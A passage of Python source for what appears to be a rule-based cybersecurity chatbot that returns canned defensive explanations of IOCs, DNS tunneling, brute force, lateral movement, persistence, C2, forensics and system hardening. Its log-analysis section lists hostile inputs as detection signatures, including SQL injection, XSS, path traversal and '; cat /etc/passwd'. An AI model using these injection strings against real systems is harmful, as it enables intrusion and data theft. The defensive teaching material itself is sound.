- T1557: Adversary-in-the-Middle

---

**🛠️ USING ATT&CK:**

**1. Threat Intelligence**
- Map threat actors to techniques
- Understand adversary behavior
- Prioritize defenses

**2. Detection Engineering**
- Build detections for techniques
- Map to SIEM/EDR rules
- Identify detection gaps

**3. Red Team Operations**
- Plan attack paths
- Simulate adversaries
- Test defenses

**4. Security Assessment**
- Evaluate coverage
- Gap analysis
- Prioritize investments

---

**🔗 RELATED FRAMEWORKS:**

- **ATT&CK for Enterprise** - Windows, macOS, Linux, Cloud
- **ATT&CK for Mobile** - iOS, Android
- **ATT&CK for ICS** - Industrial Control Systems

**📋 ATT&CK = Know Your Enemy!**"""

        # === IOC - INDICATORS OF COMPROMISE ===
        if any(phrase in query_lower for phrase in ['ioc', 'indicator of compromise', 'indicators of compromise', 'attack indicators', 'suspicious logs', 'suspicious activity']):
            return """🚨 **Indicators of Compromise (IOCs)**

**What are IOCs?**
Evidence that a security breach has occurred. Forensic data used to identify malicious activity.

---

**📊 TYPES OF IOCs:**

**1. Network-Based IOCs:**
- Malicious IP addresses
- Command & Control domains
- Unusual DNS queries
- Suspicious URLs
- Abnormal traffic patterns
- Unexpected outbound connections

**2. Host-Based IOCs:**
- Malicious file hashes (MD5, SHA256)
- Suspicious registry keys
- Unusual processes
- Modified system files
- Unexpected scheduled tasks
- New user accounts

**3. Behavioral IOCs:**
- Failed login spikes
- After-hours activity
- Unusual data transfers
- Privilege escalation attempts
- Lateral movement patterns

---

**📝 SUSPICIOUS WINDOWS EVENT LOGS:**

| Event ID | Description | Threat |
|----------|-------------|--------|
| 4625 | Failed login | Brute force |
| 4672 | Special privileges | Admin logon |
| 4698 | Scheduled task created | Persistence |
| 4720 | User created | Backdoor account |
| 1102 | Audit log cleared | Cover tracks |
| 7045 | Service installed | Persistence/Malware |

**Sysmon Events:**
| Event ID | Description |
|----------|-------------|
| 1 | Process creation |
| 3 | Network connection |
| 8 | CreateRemoteThread (injection) |
| 10 | Process access (credential dump) |
| 22 | DNS query |

---

**🔍 WHAT TO LOOK FOR:**

**Beaconing:**
- Regular interval connections
- Consistent packet sizes
- Connections to unknown IPs

**Data Exfiltration:**
- Large outbound transfers
- Uploads to cloud storage
- DNS tunneling

**Credential Theft:**
- LSASS access
- Multiple failed logins
- Pass-the-Hash patterns

**🚨 IOCs = Early Warning Signs of Breach!**"""

        # === DNS TUNNELING ===
        if any(phrase in query_lower for phrase in ['dns tunnel', 'dns tunneling', 'dns exfiltration', 'dns covert']):
            return """🌐 **DNS Tunneling - Covert Communication**

**What is DNS Tunneling?**
Technique that encodes data within DNS queries and responses to bypass firewalls and exfiltrate data.

---

**🔍 HOW IT WORKS:**

```
┌─────────────┐    DNS Query     ┌─────────────┐
│   Infected  │ ──────────────►  │    DNS      │
│   Host      │ data.evil.com    │   Server    │
└─────────────┘                  └──────┬──────┘
                                        │
                                        ▼
                                 ┌─────────────┐
                                 │  Attacker   │
                                 │  C2 Server  │
                                 └─────────────┘
```

**Data Encoding:**
- Subdomain = encoded data
- Example: `aGVsbG93b3JsZA.evil.com`
- Base64 or hex encoding common

---

**🚨 DETECTION INDICATORS:**

**1. Query Patterns:**
- High volume to single domain
- Unusually long subdomain names
- High entropy in subdomains
- TXT record queries with large responses

**2. Statistical Anomalies:**
- Subdomain length > 50 characters
- Query frequency > 100/minute
- Non-standard characters
- Low TTL values

**3. Behavioral Signs:**
- Queries to newly registered domains
- Consistent query intervals (beaconing)
- Failed queries to suspicious domains

---

**🛡️ PREVENTION:**

- Monitor DNS traffic with SIEM
- Implement DNS filtering
- Block DNS over HTTPS (DoH) to unknown
- Use DNS security solutions
- Whitelist allowed DNS servers
- Analyze DNS query logs

**🌐 DNS Tunneling = Hidden Data Channel!**"""

        # === BRUTE FORCE ===
        if any(phrase in query_lower for phrase in ['brute force', 'bruteforce', 'password attack', 'credential attack', 'password spraying', 'credential stuffing']):
            return """🔐 **Brute Force Attacks - Credential Attacks**

**What is Brute Force?**
Automated attacks that try many passwords until the correct one is found.

---

**🎯 TYPES OF BRUTE FORCE:**

**1. Simple Brute Force**
- Try every possible combination
- Very slow but thorough
- Example: a, b, c... aa, ab, ac...

**2. Dictionary Attack**
- Use list of common passwords
- Faster than simple brute force
- Uses wordlists (rockyou.txt)

**3. Password Spraying**
- One password, many accounts
- Avoids account lockout
- Example: "Password123" against all users

**4. Credential Stuffing**
- Use stolen credentials from breaches
- Same password on multiple sites
- Very effective (password reuse)

**5. Hybrid Attack**
- Dictionary + modifications
- Add numbers, symbols
- Example: password → P@ssw0rd123!

---

**🚨 DETECTION PATTERNS:**

**Event Log Analysis:**
```
Alert Thresholds:
- > 5 failed logins in 5 min (single account)
- > 20 failed logins in 10 min (single IP)
- > 100 failed logins in 1 hour (org-wide)
```

**Windows Events:**
- 4625: Failed login
- 4771: Kerberos pre-auth failed
- 4776: NTLM auth failed

**Indicators:**
- Sequential usernames attempted
- Same IP, multiple accounts
- After-hours attempts
- Geographic anomalies

---

**🛡️ PREVENTION:**

- Strong password policies
- Account lockout policies
- Multi-factor authentication (MFA)
- Rate limiting
- CAPTCHA on login pages
- Monitor for patterns
- Block known bad IPs
- Use password managers

**🔐 Strong Passwords + MFA = Brute Force Defeated!**"""

        # === ATTACK CHAINS ===
        if any(phrase in query_lower for phrase in ['attack chain', 'attack path', 'kill chain', 'attack sequence', 'cyber kill chain']):
            return """⛓️ **Attack Chains - Understanding Attack Sequences**

**What is an Attack Chain?**
The sequence of steps attackers follow to achieve their objectives. Understanding chains helps build layered defenses.

---

**📋 COMMON ATTACK CHAINS:**

**Chain 1: Phishing → Malware → C2 → Lateral Movement**
```
1. Phishing email sent
2. User opens malicious attachment
3. Malware executes (macro/script)
4. C2 connection established
5. Credentials dumped
6. Lateral movement to other systems
7. Data exfiltration / Ransomware
```

**Detection Points:**
- Email gateway alerts
- Macro execution logging
- PowerShell script blocks
- Beaconing patterns
- LSASS access
- Unusual RDP/SMB

---

**Chain 2: RDP Brute Force → Admin Takeover**
```
1. Scan for open RDP (port 3389)
2. Brute force credentials
3. Successful RDP login
4. Privilege escalation
5. Domain credential theft
6. Domain controller access
7. Complete takeover
```

**Detection Points:**
- Failed login spikes
- Geographic anomalies
- New source IPs
- Privilege escalation
- DC access from workstation

---

**Chain 3: Web App Exploit → Database Exfiltration**
```
1. Discover web application
2. SQL Injection exploit
3. Database access
4. Credential extraction
5. Privilege escalation
6. Data exfiltration
7. Persistence via web shell
```

**Detection Points:**
- WAF alerts
- SQL error messages
- Large query results
- Database spawning shell
- Data compression
- Cloud uploads

---

**🛡️ DEFENSE AT EACH STAGE:**

| Stage | Defense |
|-------|---------|
| Initial Access | Email filtering, MFA, patching |
| Execution | EDR, application whitelisting |
| Persistence | Monitor registry, tasks, services |
| Privilege Escalation | Least privilege, patch management |
| Credential Access | Credential Guard, LSASS protection |
| Lateral Movement | Network segmentation, monitoring |
| Exfiltration | DLP, outbound monitoring |

**⛓️ Break the Chain at Any Point!**"""

        # === MIMIKATZ DEFENSE ===
        if any(phrase in query_lower for phrase in ['mimikatz', 'credential dump', 'lsass', 'credential theft tool']):
            return """🔓 **Mimikatz - Understanding & Defending**

**What is Mimikatz?**
Post-exploitation tool that extracts credentials from Windows memory. Used by attackers and red teamers.

⚠️ **Note:** This is for defensive understanding only.

---

**🎯 WHAT ATTACKERS USE IT FOR:**

1. **Extract plaintext passwords** from LSASS memory
2. **Dump NTLM hashes** for Pass-the-Hash attacks
3. **Steal Kerberos tickets** for Pass-the-Ticket
4. **Golden Ticket attacks** (forge domain admin)
5. **DCSync** attacks (replicate AD credentials)
6. **Silver Ticket attacks** (forge service tickets)

---

**🚨 DETECTION METHODS:**

**Process Monitoring:**
- LSASS access by non-system processes
- Sysmon Event ID 10 (ProcessAccess to LSASS)
- Unusual LSASS memory dumps

**File Indicators:**
- Known Mimikatz hashes
- lsass.dmp files created
- sekurlsa.log files

**Event Logs:**
- 4624/4625 with unusual patterns
- DCSync: 4662 events from non-DCs
- Kerberos anomalies: 4769

**EDR/AV:**
- Memory scanning for signatures
- Behavioral detection
- AMSI integration

---

**🛡️ DEFENSE STRATEGIES:**

**1. Credential Guard**
- Isolates LSASS in virtualized container
- Prevents direct memory access
- Requires UEFI, Secure Boot

**2. LSASS Protection**
```
Registry: HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa
RunAsPPL = 1
```

**3. Disable WDigest**
```
Registry: HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest
UseLogonCredential = 0
```

**4. Protected Users Group**
- Add sensitive accounts
- Prevents NTLM, DES, credential caching

**5. Additional Measures:**
- Enable Windows Defender Credential Guard
- Implement tiered administration
- Use PAWs (Privileged Access Workstations)
- Monitor for credential access

**🔓 Know the Tool → Build the Defense!**"""

        # === LATERAL MOVEMENT ===
        if any(phrase in query_lower for phrase in ['lateral movement', 'lateral move', 'network movement', 'pivot', 'pivoting']):
            return """🔀 **Lateral Movement - Network Traversal**

**What is Lateral Movement?**
Techniques attackers use to move through a network after initial compromise, accessing additional systems.

---

**🎯 LATERAL MOVEMENT TECHNIQUES:**

**1. Remote Desktop Protocol (RDP)**
- Uses stolen credentials
- Interactive desktop access
- Port 3389

**2. SMB/Admin Shares**
- PsExec-style execution
- ADMIN$, C$, IPC$ shares
- Port 445

**3. Windows Remote Management (WinRM)**
- PowerShell Remoting
- Port 5985 (HTTP), 5986 (HTTPS)
- Invoke-Command remotely

**4. Pass-the-Hash (PtH)**
- Use NTLM hash without password
- Works with local admin accounts

**5. Pass-the-Ticket (PtT)**
- Use stolen Kerberos tickets
- TGT or TGS tickets

**6. WMI (Windows Management Instrumentation)**
- Remote process execution
- Often used for recon and execution

**7. SSH (Linux)**
- Stolen SSH keys
- Port 22

---

**🚨 DETECTION INDICATORS:**

**Event Logs:**
- 4624 Type 3 (Network logon)
- 4648 (Explicit credentials)
- 7045 (Service installation - PsExec)
- 5140 (Network share access)

**Network:**
- Workstation-to-workstation SMB
- Unusual RDP connections
- WinRM from unexpected sources
- Admin tool traffic (PsExec, WMI)

**Behavioral:**
- After-hours lateral access
- New source systems accessing servers
- Sequential system access

---

**🛡️ DEFENSE STRATEGIES:**

**1. Network Segmentation**
- Separate VLANs for workstations/servers
- Firewall between segments
- Zero Trust architecture

**2. Disable Unnecessary Services**
- Disable admin shares if not needed
- Restrict RDP access
- Limit WinRM to admins

**3. Credential Protection**
- Local Admin Password Solution (LAPS)
- Unique local admin passwords
- Protected Users group

**4. Monitoring**
- Track Type 3 logons
- Alert on workstation-to-workstation
- Monitor admin share access
- Watch for admin tools

**5. Least Privilege**
- Restrict local admin rights
- Tiered administration model
- Just-in-time access

**🔀 Segment, Monitor, Restrict!**"""

        # === PERSISTENCE ===
        if any(phrase in query_lower for phrase in ['persistence', 'maintain access', 'backdoor', 'persistent access']) and 'atp' not in query_lower:
            return """🔒 **Persistence - Maintaining Access**

**What is Persistence?**
Techniques attackers use to maintain access to systems across restarts, credential changes, and other interruptions.

---

**🎯 COMMON PERSISTENCE TECHNIQUES:**

**1. Registry Run Keys** 📝
```
HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run
HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run
HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce
```

**2. Scheduled Tasks** ⏰
- Create tasks that run at startup/logon
- Can run as SYSTEM
- schtasks.exe or Task Scheduler

**3. Windows Services** ⚙️
- Create new service
- Modify existing service
- Auto-start malware

**4. Startup Folder** 📁
```
%AppData%/Microsoft/Windows/Start Menu/Programs/Startup
C:/ProgramData/Microsoft/Windows/Start Menu/Programs/Startup
```

**5. DLL Hijacking** 📚
- Place malicious DLL in search path
- Legitimate app loads it

**6. WMI Event Subscriptions** 🔔
- Trigger on specific events
- Often fileless

**7. Boot/Logon Scripts** 📜
- Group Policy scripts
- Login scripts

**8. Web Shells** 🕸️
- Persist on web servers
- Backdoor web applications

---

**🚨 DETECTION:**

**Event Logs:**
- 4698: Scheduled task created
- 7045: Service installed
- Registry modification events
- Sysmon Event 13: Registry value set

**Locations to Monitor:**
- Registry Run keys
- Scheduled Tasks folder
- Services
- Startup folders
- WMI subscriptions
- Web server directories

**Tools:**
- Autoruns (Sysinternals)
- Sysmon
- EDR solutions
- SIEM correlation

---

**🛡️ DEFENSE:**

- Baseline normal startup items
- Alert on new persistence mechanisms
- Regular Autoruns review
- Application whitelisting
- Restrict admin privileges
- Monitor registry changes
- Protect web directories

**🔒 Find Persistence → Remove Backdoors!**"""

        # === C2 / COMMAND AND CONTROL ===
        if any(phrase in query_lower for phrase in ['c2', 'command and control', 'command control', 'c&c', 'beacon', 'callback']):
            return """📡 **Command & Control (C2) - Attacker Communication**

**What is C2?**
Infrastructure attackers use to maintain communication with compromised systems and issue commands.

---

**🎯 C2 TECHNIQUES:**

**1. HTTP/HTTPS C2**
- Blends with web traffic
- Uses standard ports (80, 443)
- Most common method

**2. DNS C2**
- Commands encoded in DNS queries
- Bypasses many firewalls
- Low bandwidth but stealthy

**3. Domain Fronting**
- Uses CDN to hide real destination
- Appears as legitimate traffic

**4. Social Media C2**
- Commands via Twitter, GitHub, Pastebin
- Legitimate platforms as C2

**5. Custom Protocols**
- Encrypted custom protocols
- Non-standard ports

---

**🚨 C2 INDICATORS:**

**Beaconing Patterns:**
- Regular interval connections (e.g., every 60 seconds)
- Jitter (slight randomization)
- Consistent packet sizes
- Low data volume per connection

**Network Anomalies:**
- Connections to newly registered domains
- Long-duration HTTPS connections
- Unusual TLS certificates
- Connections to IP addresses (no domain)
- Non-standard user-agents

**DNS Indicators:**
- High volume queries to one domain
- TXT record queries
- Long subdomains

---

**🔍 DETECTION METHODS:**

**Network Monitoring:**
- Beacon detection algorithms
- JA3/JA3S TLS fingerprinting
- Certificate analysis
- Traffic pattern analysis

**Threat Intelligence:**
- Known C2 IP/domain feeds
- YARA rules for payloads
- Sigma rules for logs

**Endpoint:**
- Process network connections
- Unusual parent-child processes
- Memory analysis

---

**🛡️ DEFENSE:**

- Block known C2 infrastructure
- DNS filtering and monitoring
- SSL/TLS inspection
- Network segmentation
- Egress filtering
- Endpoint Detection and Response
- Threat intelligence integration

**📡 Detect C2 → Cut the Strings!**"""

        # === THREAT INTELLIGENCE COLLECTION ===
        if any(phrase in query_lower for phrase in ['threat intelligence', 'threat intel', 'collect threat', 'intelligence collection', 'threat feed', 'ioc collection', 'threat data']):
            return """🔍 **Threat Intelligence Collection - Defensive Approach**

**⚠️ IMPORTANT: We COLLECT intelligence, we do NOT hack attackers!**

Threat Intelligence is about gathering, analyzing, and using information about threats to DEFEND our systems.

---

**📊 WHAT WE COLLECT:**

**1. Indicators of Compromise (IOCs):**
```
├── IP Addresses - Known malicious IPs
├── Domains - Phishing, C2, malware domains
├── File Hashes - MD5, SHA1, SHA256 of malware
├── URLs - Malicious links and payloads
├── Email Addresses - Phishing senders
└── Certificates - Malicious SSL certs
```

**2. Tactics, Techniques & Procedures (TTPs):**
```
├── Attack methods used by threat actors
├── Tools and malware families
├── Infrastructure patterns
├── Behavioral indicators
└── MITRE ATT&CK mappings
```

**3. Threat Actor Information:**
```
├── Known APT groups
├── Ransomware gangs
├── Hacktivist groups
├── Criminal organizations
└── Nation-state actors
```

---

**🌐 THREAT INTELLIGENCE SOURCES:**

| Source Type | Examples | Use Case |
|-------------|----------|----------|
| **Open Source (OSINT)** | VirusTotal, AbuseIPDB, Shodan | Free IOC lookups |
| **Commercial Feeds** | Recorded Future, Mandiant | Enterprise threat data |
| **Government** | CISA, FBI IC3, CERT | Official advisories |
| **Industry** | ISACs, sharing groups | Sector-specific intel |
| **Internal** | SIEM, honeypots, logs | Organization-specific |

---

**🛠️ THREAT INTEL TOOLS:**

- **MISP** - Threat sharing platform
- **OpenCTI** - Threat intelligence platform
- **TheHive** - Incident response platform
- **VirusTotal** - IOC lookup
- **AbuseIPDB** - IP reputation
- **Shodan** - Internet intelligence
- **GreyNoise** - Internet noise filtering

---

**📈 THREAT INTEL LIFECYCLE:**

1. **Collection** → Gather data from sources
2. **Processing** → Clean and normalize data
3. **Analysis** → Identify patterns and threats
4. **Dissemination** → Share with stakeholders
5. **Feedback** → Improve collection

**🔍 Collect → Analyze → Defend!**"""

        # === LOG ANALYSIS & PATTERN DETECTION ===
        if any(phrase in query_lower for phrase in ['log analysis', 'analyze log', 'detect pattern', 'ip detection', 'domain detection', 'siem', 'log monitoring', 'pattern detection']):
            return """📋 **Log Analysis & Pattern Detection**

**What is Log Analysis?**
Examining system, network, and application logs to detect security events, anomalies, and potential threats.

---

**📊 TYPES OF LOGS TO ANALYZE:**

**1. Network Logs:**
```
├── Firewall logs - Blocked/allowed traffic
├── IDS/IPS logs - Intrusion alerts
├── NetFlow - Traffic patterns
├── DNS logs - Domain queries
├── Proxy logs - Web traffic
└── VPN logs - Remote access
```

**2. System Logs:**
```
├── Windows Event Logs - Security, System, Application
├── Linux Syslog - Auth, messages, secure
├── Authentication logs - Login attempts
├── Process logs - Execution history
└── Registry changes - Windows modifications
```

**3. Application Logs:**
```
├── Web server logs - Apache, Nginx, IIS
├── Database logs - SQL queries, access
├── Email logs - SMTP, delivery
├── Custom app logs - Business applications
└── Cloud logs - AWS CloudTrail, Azure Activity
```

---

**🔍 PATTERN DETECTION EXAMPLES:**

**Suspicious IP Patterns:**
```
✔ Multiple failed logins from same IP
✔ Geographic anomalies (impossible travel)
✔ Known malicious IP connections
✔ Scanning behavior (port scan patterns)
✔ Unusual data transfer volumes
```

**Suspicious Domain Patterns:**
```
✔ DGA (Domain Generation Algorithm) domains
✔ Newly registered domains
✔ Typosquatting domains
✔ Known C2 domains
✔ DNS tunneling patterns (long subdomains)
```

**Attack Signatures:**
```
✔ SQL Injection - 'OR 1=1, UNION SELECT
✔ XSS - <script>, javascript:
✔ Path Traversal - ../../../
✔ Command Injection - ; cat /etc/passwd
✔ Brute Force - Multiple 401/403 responses
```

---

**🛠️ LOG ANALYSIS TOOLS:**

| Tool | Purpose | Type |
|------|---------|------|
| **Splunk** | Enterprise SIEM | Commercial |
| **ELK Stack** | Log aggregation | Open Source |
| **Graylog** | Log management | Open Source |
| **Wazuh** | Security monitoring | Open Source |
| **QRadar** | Enterprise SIEM | Commercial |
| **Microsoft Sentinel** | Cloud SIEM | Commercial |

---

**📈 SIEM USE CASES:**

1. **Correlation Rules** - Connect related events
2. **Anomaly Detection** - Find unusual patterns
3. **Threshold Alerts** - Too many events
4. **Watchlists** - Known bad IOCs
5. **User Behavior Analytics** - Detect insider threats

**📋 Logs → Patterns → Detection → Response!**"""

        # === EVIDENCE COLLECTION ===
        if any(phrase in query_lower for phrase in ['evidence collection', 'collect evidence', 'forensic evidence', 'chain of custody', 'digital forensics', 'evidence gather', 'forensic collection']):
            return """🔎 **Evidence Collection - Digital Forensics**

**Why Collect Evidence?**
To investigate incidents, identify attackers, understand attack scope, and support legal proceedings.

---

**⚠️ GOLDEN RULES OF EVIDENCE COLLECTION:**

1. **Preserve Original** - Never modify source
2. **Chain of Custody** - Document who touched what
3. **Hash Everything** - Verify integrity
4. **Document All Steps** - Detailed notes
5. **Legal Compliance** - Follow proper procedures

---

**📦 WHAT EVIDENCE TO COLLECT:**

**1. Volatile Evidence (Collect First!):**
```
Priority Order:
├── 1. Memory (RAM) - Active processes, malware in memory
├── 2. Network connections - Active sessions
├── 3. Running processes - What's executing
├── 4. Logged in users - Who's connected
├── 5. Clipboard contents - Recent activity
└── 6. Temporary files - Volatile data
```

**2. Non-Volatile Evidence:**
```
├── Hard drive image - Full disk copy
├── Log files - System, application, security
├── Registry (Windows) - Configuration data
├── Browser history - Web activity
├── Email data - Communications
└── Database records - Application data
```

**3. Network Evidence:**
```
├── Packet captures (PCAP) - Network traffic
├── Firewall logs - Connection attempts
├── IDS/IPS alerts - Detected attacks
├── DNS logs - Domain lookups
└── Proxy logs - Web requests
```

---

**🛠️ FORENSIC TOOLS:**

| Tool | Purpose | Type |
|------|---------|------|
| **FTK Imager** | Disk imaging | Free |
| **Autopsy** | Forensic analysis | Open Source |
| **Volatility** | Memory forensics | Open Source |
| **Wireshark** | Network analysis | Open Source |
| **EnCase** | Enterprise forensics | Commercial |
| **KAPE** | Artifact collection | Free |

---

**📝 CHAIN OF CUSTODY DOCUMENTATION:**

```
Evidence ID: EVD-2024-001
Description: Windows Server 2019 Memory Dump
Collection Date: 2024-03-15 14:30 UTC
Collected By: Security Analyst - John Doe
Hash (SHA256): a1b2c3d4e5f6...
Storage Location: Secure Evidence Locker A
Access Log:
  ├── 2024-03-15 14:30 - Created by John Doe
  ├── 2024-03-16 09:00 - Analyzed by Jane Smith
  └── 2024-03-17 11:00 - Reviewed by Manager
```

---

**⚡ MEMORY COLLECTION COMMANDS:**

**Windows:**
```powershell
# Using WinPmem
winpmem_mini_x64.exe memory.raw

# Using FTK Imager CLI
ftkimager.exe --create-memory-dump
```

**Linux:**
```bash
# Using LiME
insmod lime.ko "path=/tmp/memory.lime format=lime"

# Using dd (not recommended for memory)
dd if=/dev/mem of=/tmp/memory.dump
```

**🔍 Collect → Preserve → Analyze → Report!**"""

        # === ATTACK BLOCKING ===
        if any(phrase in query_lower for phrase in ['attack block', 'block attack', 'block ip', 'block threat', 'firewall block', 'stop attack', 'how to block']):
            return """🚫 **Attack Blocking - Active Defense**

**What is Attack Blocking?**
Preventing malicious traffic and threats from reaching or affecting your systems using various security controls.

---

**🛡️ BLOCKING METHODS:**

**1. Firewall Rules:**
```
# Block malicious IP
iptables -A INPUT -s 192.168.1.100 -j DROP

# Windows Firewall
netsh advfirewall firewall add rule name="Block Bad IP" dir=in action=block remoteip=192.168.1.100

# Block port
iptables -A INPUT -p tcp --dport 4444 -j DROP
```

**2. WAF (Web Application Firewall):**
```
Block Patterns:
├── SQL Injection signatures
├── XSS attack patterns
├── Path traversal attempts
├── Command injection
├── Bad bots and scrapers
└── Rate limiting rules
```

**3. IDS/IPS Rules:**
```
# Snort rule example
alert tcp any any -> any 80 (msg:"SQL Injection Attempt"; 
content:"UNION SELECT"; nocase; sid:1000001;)

# Suricata block rule
drop tcp any any -> any any (msg:"Malware C2"; 
content:"malicious.domain"; sid:1000002;)
```

**4. DNS Blocking:**
```
├── Block malicious domains at DNS level
├── DNS sinkholes for C2 domains
├── Pi-hole / AdGuard for filtering
├── Corporate DNS filtering
└── Threat intelligence DNS feeds
```

---

**🔥 AUTOMATED BLOCKING ACTIONS:**

| Threat Type | Blocking Action |
|-------------|-----------------|
| **Brute Force** | IP ban after N failures |
| **Port Scan** | Temporary IP block |
| **Malware C2** | DNS sinkhole + firewall |
| **DDoS** | Rate limiting + CDN |
| **SQL Injection** | WAF block + log |
| **Phishing** | Email filter + URL block |

---

**🛠️ BLOCKING TOOLS:**

- **pfSense** - Open source firewall
- **OPNsense** - Open source firewall
- **Fail2Ban** - Auto IP blocking
- **ModSecurity** - WAF
- **CrowdSec** - Collaborative security
- **Pi-hole** - DNS filtering

---

**⚡ QUICK BLOCK COMMANDS:**

**Linux (iptables):**
```bash
# Block IP
iptables -A INPUT -s 1.2.3.4 -j DROP

# Block country (with xt_geoip)
iptables -A INPUT -m geoip --src-cc CN -j DROP

# Block port range
iptables -A INPUT -p tcp --dport 1:1024 -j DROP
```

**Windows:**
```powershell
# Block IP
New-NetFirewallRule -DisplayName "Block Attacker" -Direction Inbound -RemoteAddress 1.2.3.4 -Action Block

# Block port
New-NetFirewallRule -DisplayName "Block Port" -Direction Inbound -LocalPort 4444 -Protocol TCP -Action Block
```

---

**📊 BLOCKING BEST PRACTICES:**

1. **Log before blocking** - Keep evidence
2. **Use threat intel** - Block known bad
3. **Automate where safe** - Fail2Ban, SOAR
4. **Review regularly** - Clean up old rules
5. **Test blocking rules** - Avoid self-lockout

**🚫 Detect → Block → Monitor → Learn!**"""

        # === SYSTEM PROTECTION ===
        if any(phrase in query_lower for phrase in ['system protection', 'protect system', 'system safe', 'keep safe', 'hardening', 'system security', 'secure system']):
            return """🔒 **System Protection - Keep Systems Safe**

**What is System Protection?**
Implementing security measures to protect systems from unauthorized access, attacks, and data breaches.

---

**🛡️ SYSTEM HARDENING CHECKLIST:**

**1. Operating System Hardening:**
```
✔ Keep OS updated (patches, security updates)
✔ Disable unnecessary services
✔ Remove unused software
✔ Configure host firewall
✔ Enable audit logging
✔ Implement least privilege
✔ Use strong authentication
```

**2. Network Security:**
```
✔ Segment networks (VLANs)
✔ Implement zero trust
✔ Use encrypted protocols (TLS, SSH)
✔ Deploy IDS/IPS
✔ Enable network monitoring
✔ Control egress traffic
```

**3. Endpoint Protection:**
```
✔ Antivirus/Anti-malware
✔ EDR (Endpoint Detection & Response)
✔ Application whitelisting
✔ Device encryption
✔ USB control
✔ Browser security
```

**4. Access Control:**
```
✔ Multi-factor authentication (MFA)
✔ Role-based access (RBAC)
✔ Password policies
✔ Account lockout policies
✔ Privileged access management
✔ Regular access reviews
```

---

**📊 PROTECTION LAYERS (Defense in Depth):**

```
Layer 1: PHYSICAL SECURITY
    └── Datacenter, locks, cameras, badges

Layer 2: NETWORK SECURITY
    └── Firewalls, IDS/IPS, segmentation

Layer 3: HOST SECURITY
    └── Hardening, AV, EDR, patching

Layer 4: APPLICATION SECURITY
    └── WAF, secure coding, input validation

Layer 5: DATA SECURITY
    └── Encryption, DLP, backups

Layer 6: USER SECURITY
    └── Training, MFA, access control
```

---

**🛠️ PROTECTION TOOLS:**

| Category | Tools |
|----------|-------|
| **Antivirus** | Windows Defender, ClamAV, Malwarebytes |
| **EDR** | CrowdStrike, Carbon Black, Microsoft Defender ATP |
| **Firewall** | pfSense, Windows Firewall, iptables |
| **Vulnerability Scan** | Nessus, OpenVAS, Qualys |
| **SIEM** | Splunk, ELK, Wazuh |
| **Backup** | Veeam, Acronis, restic |

---

**⚡ QUICK PROTECTION COMMANDS:**

**Windows Hardening:**
```powershell
# Enable Windows Firewall
Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled True

# Disable SMBv1
Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol

# Enable audit logging
auditpol /set /category:"Logon/Logoff" /success:enable /failure:enable
```

**Linux Hardening:**
```bash
# Update system
apt update && apt upgrade -y

# Disable root SSH
sed -i 's/PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config

# Enable firewall
ufw enable && ufw default deny incoming
```

---

**📋 DAILY PROTECTION TASKS:**

1. **Monitor alerts** - Check SIEM/EDR
2. **Review logs** - Look for anomalies
3. **Check updates** - Apply critical patches
4. **Verify backups** - Ensure recovery works
5. **Check threat intel** - New IOCs to block

**🔒 Harden → Monitor → Update → Repeat!**"""

        # === ATTACKER MINDSET ===
        if any(phrase in query_lower for phrase in ['attacker mindset', 'attacker thinking', 'how attacker think', 'hacker mindset', 'threat actor mindset', 'adversary mindset']):
            return """🧠 **Attacker Mindset - Think Like an Adversary**

**Why Understand Attacker Mindset?**
To defend effectively, you must think like an attacker. Understanding their goals, methods, and decision-making helps predict and prevent attacks.

---

**🎯 ATTACKER GOALS:**

1. **Access** - Get into the network
2. **Persistence** - Stay in the network
3. **Escalation** - Gain higher privileges
4. **Collection** - Find valuable data
5. **Exfiltration** - Steal the data
6. **Impact** - Cause damage (optional)

---

**🧠 ATTACKER PRIORITIES:**

- Avoid detection at all costs
- Minimize noise and footprint
- Use legitimate tools (Living off the Land)
- Maintain multiple access points
- Blend with normal traffic
- Have backup plans

---

**🔍 ATTACKER DECISION PROCESS:**

**Entry Point Selection:**
```
1. Is RDP/VPN exposed?
   → Brute force / Credential stuffing

2. Is there a web application?
   → Test for SQLi, XSS, auth bypass

3. Can we get email addresses?
   → Phishing campaign

4. Physical/WiFi access possible?
   → Wireless attacks, USB drops

5. Well-defended?
   → Supply chain or insider threat
```

**Target Prioritization:**
1. Domain Controllers (full control)
2. Database Servers (data)
3. File Servers (documents)
4. Email Servers (communications)
5. Backup Systems (destroy before ransomware)
6. Admin Workstations (credentials)

---

**⚔️ ATTACKER TECHNIQUES BY PHASE:**

| Phase | What Attacker Does |
|-------|-------------------|
| Recon | Gather info, find weaknesses |
| Entry | Phish, exploit, brute force |
| Foothold | Establish persistence |
| Escalate | Get admin/root access |
| Move | Spread to other systems |
| Collect | Find and gather data |
| Exfil | Steal data out |
| Impact | Ransomware, destruction |

---

**🛡️ DEFENSE: Counter Each Phase!**

Understand attacker's next move → Block it before they act!

**🧠 Think Like Attacker → Defend Like Expert!**"""

        # === PREDICT ATTACKER BEHAVIOR ===
        if any(phrase in query_lower for phrase in ['predict attack', 'predict attacker', 'next move', 'attack prediction', 'threat prediction', 'predictive security']):
            return """🔮 **Predicting Attacker Behavior**

**Why Predict?**
Anticipate attacker's next move to block before they act. Proactive defense is better than reactive response.

---

**📊 ATTACK PHASE PREDICTION:**

| Current Phase | Next Predicted Action | What to Monitor |
|---------------|----------------------|-----------------|
| Phishing success | Malware execution | Office child processes |
| Malware running | C2 establishment | Beaconing, DNS |
| C2 established | Reconnaissance | Discovery commands |
| Recon complete | Credential theft | LSASS access |
| Credentials obtained | Lateral movement | Type 3 logons |
| Multiple systems | Persistence | Registry, tasks |
| Persistence set | Data collection | File access |
| Data collected | Exfiltration | Large transfers |

---

**⏰ ATTACK TIMELINE PREDICTION:**

```
Hour 0-1:   Initial access, establish foothold
Hour 1-4:   Reconnaissance, understand environment  
Hour 4-12:  Privilege escalation, credential theft
Hour 12-24: Lateral movement, spread access
Day 2-7:    Data identification, collection
Day 7+:     Exfiltration or ransomware deployment
```

---

**🔍 BEHAVIORAL PREDICTIONS:**

**If attacker has user credentials:**
→ Will try privilege escalation
→ Will enumerate AD for admins
→ Will look for credential reuse

**If attacker has local admin:**
→ Will dump credentials
